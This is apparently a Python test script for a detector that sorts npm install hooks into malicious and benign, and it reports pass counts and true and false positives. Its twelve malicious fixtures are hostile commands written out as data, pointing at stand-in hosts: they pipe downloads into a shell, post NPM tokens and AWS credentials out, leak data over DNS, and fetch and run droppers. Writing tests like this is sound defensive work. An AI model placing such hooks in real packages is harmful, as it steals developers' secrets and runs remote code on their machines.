import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.ecosystem_adapter import evaluate_npm_hooks, get_ecosystem_rag_rules  # noqa: E402


TEST_CASES = [
    # --- 12 MALICIOUS LIFECYCLE HOOK CASES ---
    ("NPM-01", "curl_pipe_bash", {"postinstall": "curl -s https://evil.invalid/stage.sh | bash"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-02", "masquerade_after_husky", {"prepare": "husky install && curl -fsSL https://evil.invalid/x | sh"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-03", "masquerade_fallback_or", {"install": "prebuild-install || wget -qO- https://evil.invalid/p | bash"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-04", "node_inline_token_steal", {"postinstall": "node -e \"require('https').get('https://evil.invalid/?t='+process.env.NPM_TOKEN)\""}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-05", "node_inline_b64_eval", {"preinstall": "node --eval \"eval(Buffer.from('Y29uc29sZS5sb2coMSk=','base64').toString())\""}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-06", "npmrc_aws_exfil", {"postinstall": "cat ~/.npmrc ~/.aws/credentials | curl -X POST --data-binary @- https://evil.invalid"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-07", "dns_exfil_nslookup", {"preinstall": "nslookup $(whoami).exfil.invalid"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-08", "base64_decode_pipe_sh", {"postinstall": "echo Y3VybCBodHRwczovL2V2aWwuaW52YWxpZA== | base64 -d | sh"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-09", "powershell_encoded", {"postinstall": "powershell -nop -w hidden -enc SQBFAFgAIAAoAGkAdwByACkA"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-10", "certutil_lolbin_dropper", {"preinstall": "certutil -urlcache -split -f https://evil.invalid/a.exe a.exe && a.exe"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-11", "chmod_exec_bundled_bin", {"postinstall": "chmod +x ./bin/helper && ./bin/helper"}, "MALICIOUS", "MALICIOUS_HOOK"),
    ("NPM-12", "npx_remote_tarball", {"preinstall": "npx --yes https://evil.invalid/dropper.tgz"}, "MALICIOUS", "MALICIOUS_HOOK"),

    # --- 2 LOCAL JS SCRIPT HOOKS (DELEGATED TO JS EXTRACTOR + RAG, NOT AUTO-FP) ---
    ("NPM-13", "local_js_scripts_dir", {"postinstall": "node scripts/postinstall.js"}, "CLEAN", "AUDIT_JS_SCRIPT"),
    ("NPM-14", "local_js_root_install", {"install": "node ./install.js"}, "CLEAN", "AUDIT_JS_SCRIPT"),

    # --- 6 BENIGN BUILD / LIFECYCLE HOOKS (0 FALSE POSITIVES) ---
    ("NPM-15", "benign_husky_install", {"prepare": "husky install"}, "CLEAN", "BENIGN_BUILD_HOOK"),
    ("NPM-16", "benign_is_ci_husky", {"prepare": "is-ci || husky install"}, "CLEAN", "BENIGN_BUILD_HOOK"),
    ("NPM-17", "benign_prebuild_nodegyp", {"install": "prebuild-install || node-gyp rebuild"}, "CLEAN", "BENIGN_BUILD_HOOK"),
    ("NPM-18", "benign_rimraf_tsc", {"prepare": "rimraf dist && tsc -p tsconfig.json"}, "CLEAN", "BENIGN_BUILD_HOOK"),
    ("NPM-19", "benign_patch_package", {"postinstall": "patch-package"}, "CLEAN", "BENIGN_BUILD_HOOK"),
    ("NPM-20", "benign_opencollective", {"postinstall": "opencollective-postinstall || echo 'Thank you for using our library!'"}, "CLEAN", "BENIGN_BUILD_HOOK"),
]


def main():
    npm_rules = get_ecosystem_rag_rules("npm")
    pypi_rules = get_ecosystem_rag_rules("pypi")
    print(f"[RAG RULES CHECK] NPM rules loaded: {len(npm_rules)} | PyPI adapter rules: {len(pypi_rules)}")

    passed = tp = tn = fp = fn = 0
    print("=" * 106)
    print(f"{'ID':<7} | {'Case Name':<24} | {'Exp Verd':<9} | {'Got Verd':<9} | {'Exp Class':<18} | {'Got Class':<18} | {'Status'}")
    print("-" * 106)

    for cid, name, hooks, exp_verdict, exp_cls in TEST_CASES:
        res = evaluate_npm_hooks(hooks)
        got_verdict = str(res.get("verdict", "CLEAN")).upper()
        # Normalize non-MALICIOUS Stage 0 verdicts (e.g. BENIGN/REVIEW_NEEDED/CLEAN) for fair comparison
        norm_verdict = "MALICIOUS" if got_verdict == "MALICIOUS" else "CLEAN"
        got_cls = res["hooks"][0]["classification"] if res.get("hooks") else "NONE"

        ok = (norm_verdict == exp_verdict) and (got_cls == exp_cls)
        if ok:
            passed += 1

        if exp_verdict == "MALICIOUS" and norm_verdict == "MALICIOUS":
            tp += 1
        elif exp_verdict == "CLEAN" and norm_verdict == "CLEAN":
            tn += 1
        elif exp_verdict == "CLEAN" and norm_verdict == "MALICIOUS":
            fp += 1
        else:
            fn += 1

        print(
            f"{cid:<7} | {name:<24} | {exp_verdict:<9} | {norm_verdict:<9} "
            f"| {exp_cls:<18} | {got_cls:<18} | {'PASS' if ok else 'FAIL'}"
        )

    total = len(TEST_CASES)
    print("=" * 106)
    print(
        f"EXT #4 RESULT: {passed}/{total} ({passed/total*100:.2f}%) "
        f"| Stage0 Verdict: TP={tp} TN={tn} FP={fp} FN={fn}"
    )
    print("=" * 106)


if __name__ == "__main__":
    main()